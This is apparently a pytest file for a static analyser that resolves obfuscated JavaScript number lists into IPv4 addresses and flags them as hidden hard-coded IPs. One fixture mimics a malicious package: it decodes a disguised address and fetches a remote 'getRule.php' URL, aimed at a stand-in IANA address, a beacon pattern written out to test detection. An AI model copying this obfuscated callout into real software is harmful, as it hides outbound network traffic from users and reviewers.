"""`lang.fold` folds a list of numbers joined with `"."` into an IPv4 address (step 4 M3,
decision 0045): `license-update-checker@1.0.0`'s shape. Parsed, never run; addresses are TEST-NET
or IANA special-purpose ones."""

import pytest

from kitsunox.lang.fold import Fold, Folder
from kitsunox.lang.javascript import _parser, analyse_source
from kitsunox.rules.folded import indicators


def folded(source: str) -> Fold | None:
    """The fold of `x = <expr>`'s `<expr>`, the file's last statement."""
    parser, _ = _parser("javascript")
    statement = parser.parse(source.encode()).root_node.named_children[-1]
    right = statement.named_children[0].child_by_field_name("right")
    assert right is not None
    return Folder().fold(right)


# 192.0.0.9 (IANA's PCP anycast: global, nobody's server) encoded as license-update-checker does:
# each octet + 37 mod 256, reversed.
ENCODED = "46, 37, 37, 229"
CHECKER = f"""export async function getRule(receiver) {{
    const input = '{ENCODED}';
    const parts = input.split(",").map(part => part.trim());
    const ip = parts.map(Number).map(octet => (octet - 37 + 256) % 256).reverse().join(".");
    const serverUrl = `http://${{ip}}/getRule.php`;
    return fetch(serverUrl + "?receiver=" + receiver);
}}
"""


@pytest.mark.parametrize(
    ("source", "value"),
    [
        ('x = [192, 0, 0, 9].join(".")', "192.0.0.9"),
        ('x = [0xc0, 0, 0, 9].join(".")', "192.0.0.9"),
        ('x = [190 + 2, 5 - 5, 0 * 7, (19 % 10)].join(".")', "192.0.0.9"),
        ('x = [9, 0, 0, 192].reverse().join(".")', "192.0.0.9"),
        ('x = "192.0.0.9".split(".").map(Number).join(".")', "192.0.0.9"),
        ('x = "192,0,0,9".split(",").map((n) => parseInt(n, 10)).join(".")', "192.0.0.9"),
        ('x = [193, 1, 1, 10].map(function_free => function_free - 1).join(".")', "192.0.0.9"),
        ('x = [200, 8, 8, 17].map((o) => { return o - 8; }).join(".")', "192.0.0.9"),
        ('x = [195, 3, 3, 10].map(o => o ^ 3).join(".")', "192.0.0.9"),
        ('const o = [192, 0, 0, 9]; x = o.join(".")', "192.0.0.9"),
        ('x = ["192", "0", "0", "9"].map(s => +s).join(".")', "192.0.0.9"),
        ('x = [-64 % 256 + 256, 0, 0, 9].join(".")', "192.0.0.9"),
    ],
)
def test_numbers_fold_to_an_address(source: str, value: str) -> None:
    result = folded(source)
    assert result is not None and result.value == value
    assert result.hidden


@pytest.mark.parametrize(
    "source",
    [
        'x = [1, 2, 3].join(".")',  # three numbers: a version, not an address
        'x = [1, 2, 3, 4, 5].join(".")',
        'x = [256, 0, 0, 1].join(".")',
        'x = [192, 0, 0, 9].join("-")',
        'x = [192, 0, 0, n].join(".")',
        'x = [192, 0, 0, 9].map(f).join(".")',
        'x = ["192", "0", "0", "9"].map(parseInt).join(".")',  # parseInt(s, index)
        'x = [193, 1, 1, 19].map(o => o / 2).join(".")',  # not whole
        'x = ["a", "0", "0", "9"].map(Number).join(".")',
        'x = [192, 0, 0, 9].map((a, b) => a).join(".")',
        'let o = [192, 0, 0, 9]; x = o.join(".")',
    ],
)
def test_other_lists_fold_to_nothing(source: str) -> None:
    assert folded(source) is None


def test_license_update_checker_shape_is_a_folded_ip() -> None:
    result = analyse_source(CHECKER.encode(), "javascript")
    hits = [hit for f in result.folded_strings for hit in indicators(f)]
    assert ("static.hardcoded-ip", "http://192.0.0.9") in hits


def test_a_long_chain_stops() -> None:
    chain = ".map(o => o)" * 40
    assert folded(f'x = [192, 0, 0, 9]{chain}.join(".")') is None
